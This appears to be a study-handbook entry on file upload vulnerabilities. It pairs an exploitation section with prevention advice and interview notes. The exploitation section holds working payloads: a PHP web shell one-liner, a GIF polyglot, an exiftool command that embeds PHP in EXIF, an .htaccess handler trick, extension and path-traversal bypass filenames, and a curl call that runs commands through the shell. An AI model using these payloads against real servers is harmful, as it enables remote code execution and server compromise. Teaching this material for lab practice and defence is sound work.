<!-- status: done -->
## WEB-SRV-03 · File Upload Vulnerabilities {#web-srv-03}


> **Level** Intermediate · **Prereqs** [Source→Sink](#web-fnd-03) · **Goal** get a dangerous file past upload checks.  
> **Lab** [PortSwigger Web Security Academy](https://portswigger.net/web-security/file-upload)  
> **🔧 Payload bank** [File Upload Vulnerabilities](#web-hunt-34)

> ⚠ **Lab / authorised use only — can modify data, run code, or disrupt service.** Use non-destructive proofs; never run in production.

### At a glance
**Definition:** the app lets users upload files but doesn't properly validate what it accepts or where it stores them, so an attacker uploads a malicious file — often a web shell — and gets it executed.
**Think of it like:** the hotel accepts guest "photos" for the gallery, and someone uploads a disguised worker (`shell.php`) who starts opening doors.
**Maps to:** the "photo" = a file whose real content is server-side code · "opens doors" = the upload folder executes code when the file is requested.
**Placement:** OWASP **2025 A05 Injection / A02 Misconfiguration** (2021 A04/A05) · **CWE-434**

### How it works
**Weaknesses:** no type check (upload `.php`/`.jsp` directly); weak type check (fake `Content-Type`, double extension `shell.php.jpg`, null byte, case tricks); an executable upload directory with predictable paths.

### Impact
Uploading and executing server-side code (a web shell) usually means **remote code execution** and full server compromise.

### Where to look
Avatar/profile, document, image and attachment uploads; anywhere a file is stored and later served.

### How to find it
**Black-box:** upload an allowed file, then try a server-side script; tamper `Content-Type`, filename and extension; check whether the uploaded file is reachable and executed.

### Exploitation SOP
**Method:** upload an allowed file first (learn the rules), then climb the bypass ladder until a server-executable file lands in an executable folder, then browse to it and pass a command. [HackTricks · PayloadsAllTheThings]

**1 · Extension-filter bypass ladder**

| Layer checked | Bypass |
|---|---|
| Block-list of exact extensions | alternates: `.phtml`, `.php5`, `.php7`, `.phar`, `.pht`, `.cgi`; ASP: `.aspx`, `.asp;.jpg` |
| Case-sensitive block-list | `shell.pHp`, `shell.AsPx` |
| "Must contain an image extension" | **double extension** `shell.jpg.php`, or `shell.php.jpg` where only the last is checked |
| Trailing char tricks | `shell.php.` (trailing dot), `shell.php%20`, `shell.php%00.jpg` (null byte, legacy) |
| Apache config upload | drop `.htaccess` with `AddType application/x-httpd-php .rce`, then upload `shell.rce` |
| Windows NTFS | `shell.aspx:.jpg` / `shell.php::$DATA` |

**2 · Content-Type bypass:** keep the script body, set the header to an allowed type — `Content-Type: image/png` (or `image/gif`, `application/octet-stream`); try sending the header twice (allowed + disallowed). [HackTricks]

**3 · Magic-byte / polyglot bypass:** when content is sniffed, prepend real image bytes so the sniff passes while the script still runs — e.g. start the file with `GIF89a;` then `<?php system($_GET['cmd']); ?>`, or inject the payload into EXIF with `exiftool -Comment='<?php system($_POST[cmd]);__halt_compiler();?>' img.jpg`. [HackTricks]

**4 · Execute:** browse to the stored file and pass a command, e.g. `curl "https://app/uploads/shell.jpg?cmd=id"` → `www-data`.

**5 · Non-RCE impact when the folder can't execute:** an SVG with embedded script → **stored XSS**; a filename or EXIF field carrying an **SQLi / XSS / LFI** payload; a decompression **zip bomb** (DoS); ImageMagick *ImageTragick* (CVE-2016-3714). [PayloadsAllTheThings]

**6 · More vectors [PayloadsAllTheThings].**
- **Filename path traversal:** a name like `../../var/www/html/shell.php` (or URL-encoded) escapes the upload dir so the file lands somewhere executable or overwrites a real file.
- **Framework config-file drops** (when you can choose the path/name): `.htaccess` (Apache), `web.config` (IIS), `uwsgi.ini`, a Python `__init__.py` on the import path, or a dependency manifest — each turns an "upload" into code execution without a script extension.
- **Image-parser file read:** ImageMagick **CVE-2022-44268** — a crafted PNG makes the server embed the contents of a local file into the output image; download the result and extract the leaked file.
- **Picture compression/metadata polyglots:** survive resize by hiding the payload where re-encoding won't strip it; store PHP in a PNG `tEXt`/`zTXt` chunk or JPEG comment.

### Vulnerable vs secure code
```text
❌ trust the Content-Type / extension; store in a web-executable folder
✅ verify real content (magic bytes) + allow-list types; store outside the web root;
   non-executable folder; random file names; serve downloads via a handler
```

### Prevention
- **Allow-list** permitted extensions/types and **verify the actual content** (magic bytes), not just the extension or `Content-Type`.
- Store uploads **outside the web root** or on a separate domain; **rename** to random values.
- Ensure the upload directory is **not executable**.

### Tools, commands & labs
Burp Repeater (tamper filename / `Content-Type` / body); `exiftool` and `hexedit` (forge magic bytes / embed payloads); `curl -F 'file=@shell.php;type=image/png'`; **fuxploider**, **upload-scanner**; SecLists content-type wordlist. PortSwigger file-upload labs; TryHackMe upload rooms.

### Interview Q&A
**Q: How do you prevent insecure file uploads?** "Verify the real content with magic bytes, allow-list the types, store outside the web root in a non-executable folder with random names, and serve downloads through a handler. Never trust the `Content-Type` or extension alone, because `shell.php.jpg`, a fake content type or a null byte beat those."

### Revision box
- File upload = run an uploaded web shell → RCE (CWE-434).
- Extension ladder: `.phtml/.php5/.phar` → double `shell.jpg.php` → trailing `.`/`%20`/`%00` → `.htaccess` `AddType`.
- Content-Type spoof (`image/png`); magic-byte/polyglot (`GIF89a;` + PHP, or EXIF via exiftool).
- No-RCE impact: SVG→stored XSS, EXIF/filename→SQLi/XSS/LFI, zip bomb→DoS, ImageTragick.
- Fix: **content-verified allow-list + non-executable storage outside web root + random names + handler download**.

☐ Server-side script uploads? ☐ Type check bypassable? ☐ File reachable and executed? ☐ Stored non-executably outside web root?

### Common mistakes & conflicts
- Checking only the extension or `Content-Type`.
- Serving uploads from an executable directory under the web root.

### Related topics
[WEB-SRV-01 · Path Traversal](#web-srv-01) · [WEB-INJ-05 · Command Injection](#web-inj-05) · [WEB-SRV-04 · Deserialization](#web-srv-04)

### Sources
Web_Security_Complete_Reference.docx (ch.27) · Web_Security_SUPER_Study_Note.md (§24) · Web_Security_Cheat_Sheet.md (#24) · Offensive-Security-Playbook-OneNote-Notes.md (§8.2) · [HackTricks] File Upload + PayloadsAllTheThings (extension ladder, Content-Type/magic-byte/polyglot, `.htaccess`, non-RCE impacts)
